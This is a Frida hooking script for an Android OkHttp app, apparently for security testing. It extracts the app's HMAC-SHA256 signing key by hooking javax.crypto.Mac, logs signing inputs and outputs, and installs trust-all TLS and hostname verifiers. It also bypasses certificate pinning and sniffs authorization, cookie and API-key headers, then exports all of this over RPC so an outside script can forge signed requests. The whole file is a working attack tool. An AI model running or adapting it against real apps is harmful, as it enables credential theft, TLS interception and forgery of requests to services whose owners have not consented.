'use strict';

// target: example Android app (OkHttp 3.x / 4.x), instrumented during an authorized assessment
// v22.3: adds HMAC signing key extraction via javax.crypto.Mac hooks
//         so Python can compute fresh signatures per request instead of replaying

(function () {
    var captured    = {};       // live request headers
    var signingKey  = null;     // hex-encoded HMAC-SHA256 key, once extracted
    var signingLog  = [];       // [(input_str, output_b64)] for format verification

    var TRACKED = new Set([
        "authorization", "x-api-key", "x-signature", "x-request-id",
        "x-timestamp", "x-nonce", "cookie", "user-agent",
        "x-platform", "x-version", "x-device-id", "x-app-version", "x-country"
    ]);

    function sniff(name, value) {
        if (value && (TRACKED.has(name.toLowerCase()) || name.toLowerCase().startsWith("x-"))) {
            captured[name] = value;
        }
    }

    function toHex(bytes) {
        var result = "";
        for (var i = 0; i < bytes.length; i++) {
            result += ("0" + (bytes[i] & 0xff).toString(16)).slice(-2);
        }
        return result;
    }

    Java.perform(function () {

        // ── HMAC signing key extraction ───────────────────────────────────────
        // Root cause of 403: the signature header is HMAC-SHA256 bound to timestamp+nonce.
        // We hook Mac.init() to capture the key bytes when the algo is HmacSHA256.
        // After this, Python computes valid signatures without a live app session.
        try {
            var Mac = Java.use("javax.crypto.Mac");

            // Mac.init(Key, AlgorithmParameterSpec) — called before any doFinal
            Mac.init.overload(
                "java.security.Key",
                "java.security.spec.AlgorithmParameterSpec"
            ).implementation = function (key, params) {
                try {
                    var algo = this.getAlgorithm();
                    if (algo === "HmacSHA256" && signingKey === null) {
                        var encoded = key.getEncoded();
                        signingKey = toHex(encoded);
                        console.log("[forge] signing key captured len=" + encoded.length);
                    }
                } catch (e) {}
                return this.init(key, params);
            };

            // Mac.init(Key) — single-arg overload
            Mac.init.overload("java.security.Key").implementation = function (key) {
                try {
                    var algo = this.getAlgorithm();
                    if (algo === "HmacSHA256" && signingKey === null) {
                        var encoded = key.getEncoded();
                        signingKey = toHex(encoded);
                        console.log("[forge] signing key captured (1-arg) len=" + encoded.length);
                    }
                } catch (e) {}
                return this.init(key);
            };

            // Mac.doFinal() — log input→output pairs for signing format verification
            Mac.doFinal.overload("[B").implementation = function (input) {
                var result = this.doFinal(input);
                try {
                    if (this.getAlgorithm() === "HmacSHA256" && signingLog.length < 5) {
                        var inputStr   = Java.use("java.lang.String").$new(input, "UTF-8");
                        var b64Result  = Java.use("android.util.Base64").encodeToString(result, 0);
                        signingLog.push({ input: inputStr.toString(), output: b64Result.trim() });
                    }
                } catch (e) {}
                return result;
            };

        } catch (e) {
            console.log("[forge] Mac hook failed: " + e);
        }

        // ── TrustAll + AcceptAll ─────────────────────────────────────────────
        try {
            Java.registerClass({
                name: "forge.TrustAll",
                implements: [Java.use("javax.net.ssl.X509TrustManager")],
                methods: {
                    checkClientTrusted: function () {},
                    checkServerTrusted: function () {},
                    getAcceptedIssuers: function () { return []; }
                }
            });
        } catch (e) {}

        try {
            Java.registerClass({
                name: "forge.AcceptAll",
                implements: [Java.use("javax.net.ssl.HostnameVerifier")],
                methods: {
                    verify: function () { return true; }
                }
            });
        } catch (e) {}

        // ── OkHttpClient.Builder.build() — wire TrustAll + AcceptAll ─────────
        try {
            var OkBuilder  = Java.use("okhttp3.OkHttpClient$Builder");
            var SSLContext = Java.use("javax.net.ssl.SSLContext");
            var _okBuild   = OkBuilder.build.implementation;

            OkBuilder.build.implementation = function () {
                try {
                    var trustAll  = Java.use("forge.TrustAll").$new();
                    var acceptAll = Java.use("forge.AcceptAll").$new();
                    var managers  = Java.array("javax.net.ssl.TrustManager", [trustAll]);
                    var ctx       = SSLContext.getInstance("TLS");
                    ctx.init(null, managers, null);
                    this.sslSocketFactory(ctx.getSocketFactory(), trustAll);
                    this.hostnameVerifier(acceptAll);
                } catch (e) {
                    console.log("[forge] TrustAll inject: " + e);
                }
                return _okBuild.call(this);
            };
        } catch (e) {
            console.log("[forge] OkHttpClient hook: " + e);
        }

        // ── Request.Builder header hooks (recursion-safe) ────────────────────
        try {
            var Builder = Java.use("okhttp3.Request$Builder");

            var _addHeader = Builder.addHeader
                .overload("java.lang.String", "java.lang.String").implementation;
            Builder.addHeader
                .overload("java.lang.String", "java.lang.String").implementation =
                function (name, value) {
                    sniff(name, value);
                    return _addHeader.call(this, name, value);
                };

            var _header = Builder.header
                .overload("java.lang.String", "java.lang.String").implementation;
            Builder.header
                .overload("java.lang.String", "java.lang.String").implementation =
                function (name, value) {
                    sniff(name, value);
                    return _header.call(this, name, value);
                };

            // full assembled header set via build()
            var _build = Builder.build.implementation;
            Builder.build.implementation = function () {
                var req     = _build.call(this);
                var headers = req.headers();
                var names   = headers.names().toArray();
                for (var i = 0; i < names.length; i++) {
                    sniff(names[i], headers.get(names[i]));
                }
                return req;
            };
        } catch (e) {
            console.log("[forge] Request.Builder hook: " + e);
        }

        // ── CertificatePinner bypass ─────────────────────────────────────────
        try {
            var Pinner = Java.use("okhttp3.CertificatePinner");
            Pinner.check.overload("java.lang.String", "java.util.List")
                .implementation = function () {};
            Pinner.check.overload("java.lang.String", "kotlin.jvm.functions.Function0")
                .implementation = function () {};
        } catch (_) {}

        // ── WebView fallback ─────────────────────────────────────────────────
        try {
            var WebViewClient = Java.use("android.webkit.WebViewClient");
            var _intercept    = WebViewClient.shouldInterceptRequest
                .overload("android.webkit.WebView", "android.webkit.WebResourceRequest")
                .implementation;
            WebViewClient.shouldInterceptRequest
                .overload("android.webkit.WebView", "android.webkit.WebResourceRequest")
                .implementation = function (view, req) {
                    var hdrs = req.getRequestHeaders();
                    if (hdrs !== null) {
                        var it = hdrs.entrySet().iterator();
                        while (it.hasNext()) {
                            var e = it.next();
                            sniff(e.getKey(), e.getValue());
                        }
                    }
                    return _intercept.call(this, view, req);
                };
        } catch (_) {}
    });

    // ── RPC exports ──────────────────────────────────────────────────────────
    rpc.exports = {
        getHeaders:    function () { return JSON.stringify(captured); },
        clearHeaders:  function () { captured = {}; },
        isReady:       function () { return Object.keys(captured).length > 0; },
        getSigningKey: function () { return signingKey || ""; },    // new in v22.3
        getSigningLog: function () { return JSON.stringify(signingLog); }, // new
        isKeySigned:   function () { return signingKey !== null; }  // new
    };
})();
